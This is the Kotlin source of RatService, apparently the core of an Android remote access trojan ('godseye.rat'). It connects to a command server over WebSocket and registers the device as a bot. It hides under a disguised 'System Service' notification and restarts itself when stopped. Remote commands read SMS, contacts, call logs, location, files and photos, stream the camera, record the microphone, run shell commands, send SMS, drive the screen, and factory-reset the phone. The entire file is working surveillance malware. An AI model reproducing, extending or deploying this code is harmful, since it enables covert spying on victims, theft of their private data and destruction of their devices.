package com.godseye.rat

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ServiceInfo
import android.os.*
import org.json.JSONObject
import java.net.URI
import java.util.concurrent.*
import java.util.concurrent.atomic.AtomicInteger
import org.java_websocket.client.WebSocketClient
import org.java_websocket.handshake.ServerHandshake

class RatService : Service() {

    companion object {
        private const val NOTIF_ID      = 0x6765
        private const val CHANNEL_ID    = "svc_core"
        private const val HEARTBEAT_SEC = 25L
        private const val MAX_RETRY     = 8
    }

    private val exec       = Executors.newCachedThreadPool()
    private val retryCount = AtomicInteger(0)
    private var ws         : GeWebSocket? = null
    private var hbFuture   : ScheduledFuture<*>? = null
    private val scheduler  = Executors.newSingleThreadScheduledExecutor()
    private lateinit var wl: PowerManager.WakeLock

    override fun onCreate() {
        super.onCreate()
        Config.load(this)
        acquireWakeLock()
        startForegroundCompat()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (Config.ready()) connect()
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        hbFuture?.cancel(false)
        scheduler.shutdown()
        try { ws?.close() } catch (_: Throwable) {}
        if (::wl.isInitialized && wl.isHeld) wl.release()
        exec.shutdown()
        scheduleRestart()
        super.onDestroy()
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        scheduleRestart()
        super.onTaskRemoved(rootIntent)
    }

    private fun connect() {
        ws?.close(); ws = null
        try {
            val socket = GeWebSocket(URI(Config.wsUrl()), this)
            socket.connect(); ws = socket
        } catch (_: Throwable) { scheduleRetry() }
    }

    private fun scheduleRetry() {
        val r = retryCount.getAndIncrement().coerceAtMost(MAX_RETRY)
        scheduler.schedule({ connect() }, (1L shl r) * 1000L, TimeUnit.MILLISECONDS)
    }

    private fun scheduleRestart() {
        try {
            val pi = PendingIntent.getService(this, 99,
                Intent(this, RatService::class.java),
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE)
            val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
                am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 5_000L, pi)
            else am.setExact(AlarmManager.RTC_WAKEUP,
                    System.currentTimeMillis() + 5_000L, pi)
        } catch (_: Throwable) {}
    }

    private fun startForegroundCompat() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(CHANNEL_ID, "Service",
                NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            ch.lockscreenVisibility = Notification.VISIBILITY_SECRET
            (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(ch)
        }
        val n = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle("System Service").setContentText("Running…")
                .setOngoing(true).build()
        }
        val mediaTypes = ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or
                         ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE or
                         ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
        try {
            when {
                Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE ->
                    startForeground(NOTIF_ID, n,
                        mediaTypes or ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
                Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q ->
                    startForeground(NOTIF_ID, n, mediaTypes)
                else ->
                    startForeground(NOTIF_ID, n)
            }
        } catch (t: Throwable) {
            // E.g. background camera/mic FGS restriction — degrade to plain FGS
            try { startForeground(NOTIF_ID, n) } catch (_: Throwable) {}
        }
    }

    private fun acquireWakeLock() {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "svc_core::wl")
        wl.acquire(60 * 60 * 1000L)
    }

    internal fun dispatch(raw: String) {
        exec.submit {
            try {
                val j   = JSONObject(raw)
                val cmd = j.optString("cmd", "")
                val id  = j.optString("id",  "")

                val reply: String = when (cmd) {
                    "ping"             -> JSONObject().put("type","pong").put("id",id).toString()
                    "sms"              -> Cmd.smsJson(this)
                    "contacts"         -> Cmd.contactsJson(this)
                    "calls"            -> Cmd.callsJson(this)
                    "apps"             -> Cmd.appsJson(this)
                    "loc"              -> Cmd.locJson(this)
                    "clip"             -> Cmd.clipboard(this)
                    "clip_set"         -> Cmd.setClipboard(this, j.getString("text"))
                    "clone"            -> Cmd.cloneSnapshot(this)
                    "files"            -> Cmd.filesJson(j.optString("path", "/sdcard"))
                    "tree"             -> Cmd.treeJson(j.optString("path","/sdcard"), j.optInt("depth",2))
                    "read"             -> Cmd.readFile(j.getString("path"))
                    "write"            -> Cmd.writeFile(j.getString("path"), j.getString("b64"))
                    "delete"           -> Cmd.deleteFile(j.getString("path"))
                    "upload"           -> Cmd.uploadFile(this, j.getString("path"))
                    "photos"           -> Cmd.listPhotos(this, j.optInt("limit", 200))
                    "videos"           -> Cmd.listVideos(this, j.optInt("limit", 100))
                    "get_photo"        -> Cmd.getPhoto(this, j.getLong("id"))
                    "delete_photo"     -> Cmd.deletePhoto(this, j.getLong("id"))
                    "photo"            -> Cmd.photoJson(this, j.optInt("cam", 0))
                    "cam_stream_start" -> Cmd.camStreamStart(this, j.optInt("cam",0), j.optInt("fps",2))
                    "cam_stream_stop"  -> Cmd.camStreamStop()
                    "mic"              -> Cmd.micRecord(this, j.optLong("ms", 15_000L))
                    "shell"            -> Cmd.shellExec(j.getString("cmd_str"), j.optLong("timeout_ms",10_000L))
                    "sms_send"         -> { Cmd.sendSms(this, j.getString("to"), j.getString("body"))
                                            JSONObject().put("type","sms_sent").toString() }
                    "tap"              -> Cmd.tap(j.getDouble("x").toFloat(), j.getDouble("y").toFloat())
                    "swipe"            -> Cmd.swipe(j.getDouble("x1").toFloat(), j.getDouble("y1").toFloat(),
                                                    j.getDouble("x2").toFloat(), j.getDouble("y2").toFloat(),
                                                    j.optLong("ms", 300L))
                    "long_press"       -> Cmd.longPress(j.getDouble("x").toFloat(), j.getDouble("y").toFloat())
                    "type_text"        -> Cmd.typeText(j.getString("text"))
                    "back"             -> Cmd.pressBack()
                    "home"             -> Cmd.pressHome()
                    "recents"          -> Cmd.pressRecents()
                    "notif_shade"      -> Cmd.pressNotifications()
                    "open_app"         -> Cmd.openApp(this, j.getString("pkg"))
                    "screen_dump"      -> Cmd.dumpScreen()
                    "click_text"       -> Cmd.clickText(j.getString("text"))
                    "notif_send"       -> Cmd.sendNotif(this,
                                            j.optString("title",""), j.optString("body",""),
                                            j.optString("ticker",""), j.optString("pkg",""),
                                            j.optBoolean("big_text",false))
                    "notif_cancel"     -> Cmd.cancelNotifs(this)
                    "factory_reset"    -> Cmd.factoryReset(this)
                    "lock"             -> Cmd.lockScreen(this)
                    "vibrate"          -> Cmd.vibrate(this, j.optLong("ms", 500L))
                    "torch"            -> Cmd.torch(this, j.optBoolean("on", true))
                    "sleep"            -> { Thread.sleep(j.optLong("ms",5_000L))
                                            JSONObject().put("type","awake").toString() }
                    else               -> JSONObject().put("type","unknown_cmd").put("cmd",cmd).toString()
                }

                val out = JSONObject(reply)
                if (id.isNotBlank()) out.put("id", id)
                ws?.send(out.toString())

            } catch (t: Throwable) {
                try { ws?.send(JSONObject().put("type","error")
                        .put("msg", t.message ?: "unknown").toString()) }
                catch (_: Throwable) {}
            }
        }
    }

    internal fun sendRaw(payload: String) {
        try { ws?.send(payload) } catch (_: Throwable) {}
    }

    private fun startHeartbeat() {
        hbFuture?.cancel(false)
        hbFuture = scheduler.scheduleAtFixedRate({
            try {
                if (::wl.isInitialized && !wl.isHeld) wl.acquire(60 * 60 * 1000L)
                val hb = JSONObject()
                    .put("type",    "hb")
                    .put("bot",     Config.botId)
                    .put("gen",     Config.genId)
                    .put("model",   Build.MODEL)
                    .put("brand",   Build.BRAND)
                    .put("sdk",     Build.VERSION.SDK_INT)
                    .put("ts",      System.currentTimeMillis())
                    .put("battery", getBattery())
                    .toString()
                sendRaw(hb)
            } catch (_: Throwable) {}
        }, HEARTBEAT_SEC, HEARTBEAT_SEC, TimeUnit.SECONDS)
    }

    private fun getBattery(): Int {
        return try {
            val bi = registerReceiver(null,
                IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val level = bi?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val scale = bi?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
            if (level >= 0 && scale > 0) (level * 100 / scale) else -1
        } catch (_: Throwable) { -1 }
    }

    inner class GeWebSocket(uri: URI, private val svc: RatService)
        : WebSocketClient(uri) {

        override fun onOpen(h: ServerHandshake?) {
            retryCount.set(0)
            startHeartbeat()
            exec.submit {
                val reg = JSONObject()
                    .put("type",    "register")
                    .put("bot",     Config.botId)
                    .put("gen",     Config.genId)
                    .put("model",   Build.MODEL)
                    .put("brand",   Build.BRAND)
                    .put("product", Build.PRODUCT)
                    .put("android", Build.VERSION.RELEASE)
                    .put("sdk",     Build.VERSION.SDK_INT)
                    .put("ts",      System.currentTimeMillis())
                    .toString()
                send(reg)
            }
        }

        override fun onMessage(msg: String?) {
            if (msg.isNullOrBlank()) return
            svc.dispatch(msg)
        }

        override fun onClose(code: Int, reason: String?, remote: Boolean) {
            hbFuture?.cancel(false)
            if (code != 1000) svc.scheduleRetry()
        }

        override fun onError(ex: Exception?) {
            hbFuture?.cancel(false)
            svc.scheduleRetry()
        }
    }
}
